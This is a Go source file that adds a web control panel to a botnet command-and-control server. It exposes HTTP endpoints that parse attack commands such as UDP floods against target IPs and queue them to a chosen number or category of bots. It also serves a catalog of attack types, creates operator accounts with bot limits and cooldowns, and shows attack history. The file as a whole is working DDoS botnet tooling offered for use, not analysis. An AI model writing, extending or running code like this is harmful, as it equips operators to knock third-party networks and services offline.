//go:build go1.16
// +build go1.16

package main

// webui_control.go — the full-control plane of the built-in console.
//
// This file mirrors every capability of the telnet admin console (admin.go)
// and the line API (api.go) through the web UI:
//
//   * attack launching with the exact same NewAttack/Build pipeline,
//     CanLaunchAttack cooldown/duration checks, whitelist enforcement and
//     clientList.QueueBuf delivery
//   * adduser with the same database.CreateUser semantics
//   * bot count targeting (-N) and category targeting (@source)
//   * attack catalog (the `?` help, served as structured JSON)
//   * user list and attack history views
//
// Everything runs behind the existing session auth, Origin checks and the
// activity event log. Existing CnC files are not modified: this file only
// calls the package-level functions they already export.

import (
	"encoding/json"
	"fmt"
	"net"
	"net/http"
	"regexp"
	"sort"
	"strconv"
	"strings"
)

// ---------------------------------------------------------------------------
// Controller seam (real implementation at the bottom; faked in tests)
// ---------------------------------------------------------------------------

// webuiLaunchOutcome is the result of the shared launch pipeline.
type webuiLaunchOutcome struct {
	Status  int    // HTTP status; 200 means the attack was queued
	Message string // human-readable reason when Status != 200
}

// webuiUserRow is one row of the account list (never includes passwords).
type webuiUserRow struct {
	Username      string `json:"username"`
	MaxBots       int    `json:"maxBots"`
	Admin         bool   `json:"admin"`
	DurationLimit int    `json:"durationLimit"`
	Cooldown      int    `json:"cooldown"`
}

// webuiHistoryRow is one attack-history entry.
type webuiHistoryRow struct {
	Time     int64  `json:"time"` // unix seconds
	Username string `json:"username"`
	Command  string `json:"command"`
	Duration uint32 `json:"duration"`
	MaxBots  int    `json:"maxBots"`
}

// webuiController performs the side-effecting operations of the console.
// The production wiring (cncWebuiController) calls the real CnC; tests
// substitute a fake.
type webuiController interface {
	// Launch runs the exact console pipeline: cooldown/limit check,
	// whitelist enforcement, then queueing to the bots.
	Launch(username string, command string, atk *Attack, buf []byte, botCount int, category string) webuiLaunchOutcome
	// CreateUser inserts a new non-admin account (false = exists/error).
	CreateUser(username, password string, maxBots, duration, cooldown int) bool
	// Ping reports database reachability for pre-flight checks.
	Ping() error
	// ListUsers returns all accounts (admin view).
	ListUsers() ([]webuiUserRow, error)
	// ListHistory returns recent attacks; when username is non-empty the
	// list is restricted to that user (non-admin view).
	ListHistory(username string, limit int) ([]webuiHistoryRow, error)
}

// ---------------------------------------------------------------------------
// Request validation helpers
// ---------------------------------------------------------------------------

var webuiANSIRe = regexp.MustCompile("\x1b\\[[0-9;]*[a-zA-Z]")

// webuiCleanMessage strips ANSI colour codes and normalises newlines from
// error strings that the original console formats for a terminal.
func webuiCleanMessage(s string) string {
	s = webuiANSIRe.ReplaceAllString(s, "")
	s = strings.ReplaceAll(s, "\r\n", "\n")
	s = strings.ReplaceAll(s, "\r", "")
	return strings.TrimSpace(s)
}

// webuiFormatTarget renders a parsed Attack target back to CIDR notation.
func webuiFormatTarget(prefix uint32, mask uint8) string {
	ip := net.IPv4(byte(prefix>>24), byte(prefix>>16), byte(prefix>>8), byte(prefix))
	if mask == 32 {
		return ip.String()
	}
	return fmt.Sprintf("%s/%d", ip.String(), mask)
}

// webuiAttackTargetsList returns sorted "a.b.c.d[/n]" strings for a parsed attack.
func webuiAttackTargetsList(atk *Attack) []string {
	out := make([]string, 0, len(atk.Targets))
	for prefix, mask := range atk.Targets {
		out = append(out, webuiFormatTarget(prefix, mask))
	}
	sort.Strings(out)
	return out
}

// ---------------------------------------------------------------------------
// GET /api/attacks — attack catalog + bot categories (the `?` help)
// ---------------------------------------------------------------------------

type webuiCatalogFlag struct {
	Name        string `json:"name"`
	ID          uint8  `json:"id"`
	Description string `json:"description"`
}

type webuiCatalogAttack struct {
	Name        string              `json:"name"`
	ID          uint8               `json:"id"`
	Description string              `json:"description"`
	Flags       []webuiCatalogFlag `json:"flags"`
}

// handleAttackCatalog serves the structured equivalent of the console's
// `udp ?` / flag help prompts.
func (s *webuiServer) handleAttackCatalog(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodGet {
		w.Header().Set("Allow", http.MethodGet)
		webuiWriteJSON(w, http.StatusMethodNotAllowed, webuiAPIError{"method not allowed"})
		return
	}
	sess, ok := s.sessionFromRequest(r)
	if !ok {
		webuiWriteJSON(w, http.StatusUnauthorized, webuiAPIError{"unauthorized"})
		return
	}

	// flag index: id -> (name, info)
	flagByID := map[uint8]struct {
		name string
		info FlagInfo
	}{}
	for name, info := range flagInfoLookup {
		flagByID[info.flagID] = struct {
			name string
			info FlagInfo
		}{name, info}
	}

	attacks := make([]webuiCatalogAttack, 0, len(attackInfoLookup))
	for name, info := range attackInfoLookup {
		flags := make([]webuiCatalogFlag, 0, len(info.attackFlags))
		for _, fid := range info.attackFlags {
			f, exists := flagByID[fid]
			if !exists {
				continue
			}
			// flag 25 (source) is admin-only, exactly like NewAttack enforces
			if fid == 25 && !sess.Admin {
				continue
			}
			flags = append(flags, webuiCatalogFlag{
				Name:        f.name,
				ID:          fid,
				Description: f.info.flagDescription,
			})
		}
		sort.Slice(flags, func(i, j int) bool { return flags[i].ID < flags[j].ID })
		attacks = append(attacks, webuiCatalogAttack{
			Name:        name,
			ID:          info.attackID,
			Description: info.attackDescription,
			Flags:       flags,
		})
	}
	sort.Slice(attacks, func(i, j int) bool { return attacks[i].ID < attacks[j].ID })

	// live bot categories for @category targeting
	categories := make([]string, 0, 8)
	for src := range s.cfg.Backend.BotDistribution() {
		if src != "" {
			categories = append(categories, src)
		}
	}
	sort.Strings(categories)

	webuiWriteJSON(w, http.StatusOK, map[string]interface{}{
		"attacks":   attacks,
		"categories": categories,
		"user": map[string]interface{}{
			"username": sess.Username,
			"admin":    sess.Admin,
			"maxBots":  sess.MaxBots,
		},
	})
}

// ---------------------------------------------------------------------------
// POST /api/attack — launch an attack (full console parity)
// ---------------------------------------------------------------------------

type webuiLaunchRequest struct {
	Command  string `json:"command"`
	BotCount *int   `json:"botCount"` // nil = account default; -1 = all bots
	Category string `json:"category"` // "" = any source (the @category prefix)
}

// handleLaunchAttack accepts the same command string the telnet console
// takes ("udp 192.0.2.1 60 len=512") and runs it through the identical
// server-side pipeline.
func (s *webuiServer) handleLaunchAttack(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		w.Header().Set("Allow", http.MethodPost)
		webuiWriteJSON(w, http.StatusMethodNotAllowed, webuiAPIError{"method not allowed"})
		return
	}
	if !webuiSameOrigin(r) {
		webuiWriteJSON(w, http.StatusForbidden, webuiAPIError{"cross-origin request rejected"})
		return
	}
	sess, ok := s.sessionFromRequest(r)
	if !ok {
		webuiWriteJSON(w, http.StatusUnauthorized, webuiAPIError{"unauthorized"})
		return
	}

	r.Body = http.MaxBytesReader(w, r.Body, 16384)
	var req webuiLaunchRequest
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		webuiWriteJSON(w, http.StatusBadRequest, webuiAPIError{"invalid request body"})
		return
	}
	req.Command = strings.TrimSpace(req.Command)
	req.Category = strings.TrimSpace(req.Category)
	if req.Command == "" {
		webuiWriteJSON(w, http.StatusBadRequest, webuiAPIError{"command is required"})
		return
	}
	if len(req.Command) > 1024 {
		webuiWriteJSON(w, http.StatusBadRequest, webuiAPIError{"command too long"})
		return
	}

	// Bot count: default = the account's own limit, exactly like admin.go.
	botCount := sess.MaxBots
	if req.BotCount != nil {
		botCount = *req.BotCount
	}
	if botCount == 0 || botCount < -1 {
		webuiWriteJSON(w, http.StatusBadRequest, webuiAPIError{"bot count must be -1 (all) or a positive number"})
		return
	}
	if sess.MaxBots != -1 && botCount > sess.MaxBots {
		webuiWriteJSON(w, http.StatusBadRequest, webuiAPIError{
			fmt.Sprintf("bot count exceeds your account limit (%d)", sess.MaxBots)})
		return
	}

	// @category targeting is admin-only (admin.go gates it the same way).
	if req.Category != "" {
		if !sess.Admin {
			webuiWriteJSON(w, http.StatusForbidden, webuiAPIError{"category targeting is admin-only"})
			return
		}
		if len(req.Category) > 64 {
			webuiWriteJSON(w, http.StatusBadRequest, webuiAPIError{"category too long"})
			return
		}
	}

	// Pre-flight: a down database must surface as 503, not a panic from
	// the original code's nil rows handling.
	if err := s.cfg.Controller.Ping(); err != nil {
		s.noteEvent("error", "attack rejected: database unavailable")
		webuiWriteJSON(w, http.StatusServiceUnavailable, webuiAPIError{"database unavailable: " + err.Error()})
		return
	}

	// Parse + build with the console's own pipeline (admin flag 0/1).
	adminFlag := 0
	if sess.Admin {
		adminFlag = 1
	}
	atk, err := NewAttack(req.Command, adminFlag)
	if err != nil {
		webuiWriteJSON(w, http.StatusBadRequest, webuiAPIError{webuiCleanMessage(err.Error())})
		return
	}
	buf, err := atk.Build()
	if err != nil {
		webuiWriteJSON(w, http.StatusBadRequest, webuiAPIError{webuiCleanMessage(err.Error())})
		return
	}

	outcome := s.cfg.Controller.Launch(sess.Username, req.Command, atk, buf, botCount, req.Category)
	if outcome.Status != http.StatusOK {
		level := "error"
		if outcome.Status == http.StatusConflict {
			level = "warn" // cooldown: expected, not an error
		}
		s.noteEvent(level, fmt.Sprintf("attack blocked for %s: %s", sess.Username, outcome.Message))
		webuiWriteJSON(w, outcome.Status, webuiAPIError{outcome.Message})
		return
	}

	botLabel := strconv.Itoa(botCount)
	if botCount == -1 {
		botLabel = "all"
	}
	catLabel := ""
	if req.Category != "" {
		catLabel = " @" + req.Category
	}
	s.noteEvent("warn", fmt.Sprintf("attack launched by %s: %s → %s bots%s",
		sess.Username, truncateForLog(req.Command), botLabel, catLabel))

	typeName := req.Command
	if i := strings.IndexByte(typeName, ' '); i >= 0 {
		typeName = typeName[:i]
	}
	webuiWriteJSON(w, http.StatusOK, map[string]interface{}{
		"ok":       true,
		"command":  req.Command,
		"type":     typeName,
		"duration": atk.Duration,
		"targets":  webuiAttackTargetsList(atk),
		"botCount": botCount,
		"category": req.Category,
	})
}

// ---------------------------------------------------------------------------
// GET /api/users + POST /api/users — account management (admin)
// ---------------------------------------------------------------------------

func (s *webuiServer) handleUsers(w http.ResponseWriter, r *http.Request) {
	switch r.Method {
	case http.MethodGet:
		s.handleListUsers(w, r)
	case http.MethodPost:
		s.handleCreateUser(w, r)
	default:
		w.Header().Set("Allow", "GET, POST")
		webuiWriteJSON(w, http.StatusMethodNotAllowed, webuiAPIError{"method not allowed"})
	}
}

func (s *webuiServer) handleListUsers(w http.ResponseWriter, r *http.Request) {
	sess, ok := s.sessionFromRequest(r)
	if !ok {
		webuiWriteJSON(w, http.StatusUnauthorized, webuiAPIError{"unauthorized"})
		return
	}
	if !sess.Admin {
		webuiWriteJSON(w, http.StatusForbidden, webuiAPIError{"admin only"})
		return
	}
	if err := s.cfg.Controller.Ping(); err != nil {
		webuiWriteJSON(w, http.StatusServiceUnavailable, webuiAPIError{"database unavailable: " + err.Error()})
		return
	}
	users, err := s.cfg.Controller.ListUsers()
	if err != nil {
		webuiWriteJSON(w, http.StatusServiceUnavailable, webuiAPIError{"failed to list users: " + err.Error()})
		return
	}
	webuiWriteJSON(w, http.StatusOK, map[string]interface{}{"users": users})
}

type webuiCreateUserRequest struct {
	Username      string `json:"username"`
	Password      string `json:"password"`
	MaxBots       int    `json:"maxBots"`
	DurationLimit int    `json:"durationLimit"`
	Cooldown      int    `json:"cooldown"`
}

// handleCreateUser is the `adduser` wizard of the telnet console.
func (s *webuiServer) handleCreateUser(w http.ResponseWriter, r *http.Request) {
	if !webuiSameOrigin(r) {
		webuiWriteJSON(w, http.StatusForbidden, webuiAPIError{"cross-origin request rejected"})
		return
	}
	sess, ok := s.sessionFromRequest(r)
	if !ok {
		webuiWriteJSON(w, http.StatusUnauthorized, webuiAPIError{"unauthorized"})
		return
	}
	if !sess.Admin {
		webuiWriteJSON(w, http.StatusForbidden, webuiAPIError{"admin only"})
		return
	}

	r.Body = http.MaxBytesReader(w, r.Body, 8192)
	var req webuiCreateUserRequest
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		webuiWriteJSON(w, http.StatusBadRequest, webuiAPIError{"invalid request body"})
		return
	}
	req.Username = strings.TrimSpace(req.Username)
	if req.Username == "" {
		webuiWriteJSON(w, http.StatusBadRequest, webuiAPIError{"username is required"})
		return
	}
	if len(req.Username) > 32 {
		webuiWriteJSON(w, http.StatusBadRequest, webuiAPIError{"username must be at most 32 characters"})
		return
	}
	if req.Password == "" {
		webuiWriteJSON(w, http.StatusBadRequest, webuiAPIError{"password is required"})
		return
	}
	if len(req.Password) > 32 {
		webuiWriteJSON(w, http.StatusBadRequest, webuiAPIError{"password must be at most 32 characters"})
		return
	}
	if req.MaxBots < -1 {
		webuiWriteJSON(w, http.StatusBadRequest, webuiAPIError{"max bots must be -1 (unlimited) or more"})
		return
	}
	if req.DurationLimit < 0 || req.DurationLimit > 3600 {
		webuiWriteJSON(w, http.StatusBadRequest, webuiAPIError{"duration limit must be 0 (none) to 3600 seconds"})
		return
	}
	if req.Cooldown < 0 {
		webuiWriteJSON(w, http.StatusBadRequest, webuiAPIError{"cooldown must be 0 or more"})
		return
	}

	if err := s.cfg.Controller.Ping(); err != nil {
		webuiWriteJSON(w, http.StatusServiceUnavailable, webuiAPIError{"database unavailable: " + err.Error()})
		return
	}
	if !s.cfg.Controller.CreateUser(req.Username, req.Password, req.MaxBots, req.DurationLimit, req.Cooldown) {
		s.noteEvent("warn", fmt.Sprintf("adduser failed for '%s' (exists or database error)", truncateForLog(req.Username)))
		webuiWriteJSON(w, http.StatusConflict, webuiAPIError{"user already exists or could not be created"})
		return
	}

	s.noteEvent("success", fmt.Sprintf("user created: %s (bots=%d, duration=%d, cooldown=%d)",
		req.Username, req.MaxBots, req.DurationLimit, req.Cooldown))
	webuiWriteJSON(w, http.StatusOK, map[string]interface{}{
		"ok":       true,
		"username": req.Username,
	})
}

// ---------------------------------------------------------------------------
// GET /api/history — attack history (admin: all, user: own)
// ---------------------------------------------------------------------------

func (s *webuiServer) handleHistory(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodGet {
		w.Header().Set("Allow", http.MethodGet)
		webuiWriteJSON(w, http.StatusMethodNotAllowed, webuiAPIError{"method not allowed"})
		return
	}
	sess, ok := s.sessionFromRequest(r)
	if !ok {
		webuiWriteJSON(w, http.StatusUnauthorized, webuiAPIError{"unauthorized"})
		return
	}
	if err := s.cfg.Controller.Ping(); err != nil {
		webuiWriteJSON(w, http.StatusServiceUnavailable, webuiAPIError{"database unavailable: " + err.Error()})
		return
	}

	limit := 50
	if v := r.URL.Query().Get("limit"); v != "" {
		var n int
		if _, err := fmt.Sscanf(v, "%d", &n); err == nil && n > 0 {
			limit = n
		}
	}
	if limit > 200 {
		limit = 200
	}

	// Non-admins see only their own launches; admins see everything.
	scope := ""
	if !sess.Admin {
		scope = sess.Username
	}
	rows, err := s.cfg.Controller.ListHistory(scope, limit)
	if err != nil {
		webuiWriteJSON(w, http.StatusServiceUnavailable, webuiAPIError{"failed to list history: " + err.Error()})
		return
	}
	webuiWriteJSON(w, http.StatusOK, map[string]interface{}{"history": rows})
}

// ---------------------------------------------------------------------------
// Production controller — the real CnC pipeline
// ---------------------------------------------------------------------------

// cncWebuiController wires the web console to the same package-level
// functions the telnet admin console and line API use.
type cncWebuiController struct{}

func (cncWebuiController) Ping() error {
	return database.Ping()
}

// Launch mirrors admin.go's post-parse flow exactly:
// CanLaunchAttack (duration/cooldown + history insert) → whitelist check →
// clientList.QueueBuf delivery.
func (cncWebuiController) Launch(username, command string, atk *Attack, buf []byte, botCount int, category string) webuiLaunchOutcome {
	can, err := database.CanLaunchAttack(username, atk.Duration, command, botCount, 0)
	if !can {
		msg := "attack blocked by server rules"
		if err != nil {
			msg = webuiCleanMessage(err.Error())
		}
		status := http.StatusConflict
		if strings.Contains(msg, "terminated") {
			status = http.StatusForbidden
		}
		return webuiLaunchOutcome{Status: status, Message: msg}
	}
	if database.ContainsWhitelistedTargets(atk) {
		return webuiLaunchOutcome{
			Status:  http.StatusForbidden,
			Message: "target matches a whitelisted prefix and was not queued",
		}
	}
	clientList.QueueBuf(buf, botCount, category)
	return webuiLaunchOutcome{Status: http.StatusOK}
}

func (cncWebuiController) CreateUser(username, password string, maxBots, duration, cooldown int) bool {
	return database.CreateUser(username, password, maxBots, duration, cooldown)
}

// ListUsers reads the accounts table directly (same package access to the
// shared *sql.DB; no existing file is modified). Passwords and API keys are
// never returned.
func (cncWebuiController) ListUsers() ([]webuiUserRow, error) {
	rows, err := database.db.Query(
		"SELECT username, max_bots, admin, COALESCE(duration_limit, 0), cooldown FROM users ORDER BY id ASC")
	if err != nil {
		return nil, err
	}
	defer rows.Close()
	out := []webuiUserRow{}
	for rows.Next() {
		var u webuiUserRow
		var admin int
		if err := rows.Scan(&u.Username, &u.MaxBots, &admin, &u.DurationLimit, &u.Cooldown); err != nil {
			return nil, err
		}
		u.Admin = admin == 1
		out = append(out, u)
	}
	return out, rows.Err()
}

// ListHistory reads the attack log; scope "" means all users (admin).
func (cncWebuiController) ListHistory(scope string, limit int) ([]webuiHistoryRow, error) {
	query := "SELECT h.time_sent, COALESCE(u.username, '?'), h.command, h.duration, h.max_bots " +
		"FROM history h LEFT JOIN users u ON u.id = h.user_id"
	args := []interface{}{}
	if scope != "" {
		query += " WHERE u.username = ?"
		args = append(args, scope)
	}
	query += " ORDER BY h.time_sent DESC, h.id DESC LIMIT ?"
	args = append(args, limit)

	rows, err := database.db.Query(query, args...)
	if err != nil {
		return nil, err
	}
	defer rows.Close()
	out := []webuiHistoryRow{}
	for rows.Next() {
		var h webuiHistoryRow
		if err := rows.Scan(&h.Time, &h.Username, &h.Command, &h.Duration, &h.MaxBots); err != nil {
			return nil, err
		}
		out = append(out, h)
	}
	return out, rows.Err()
}
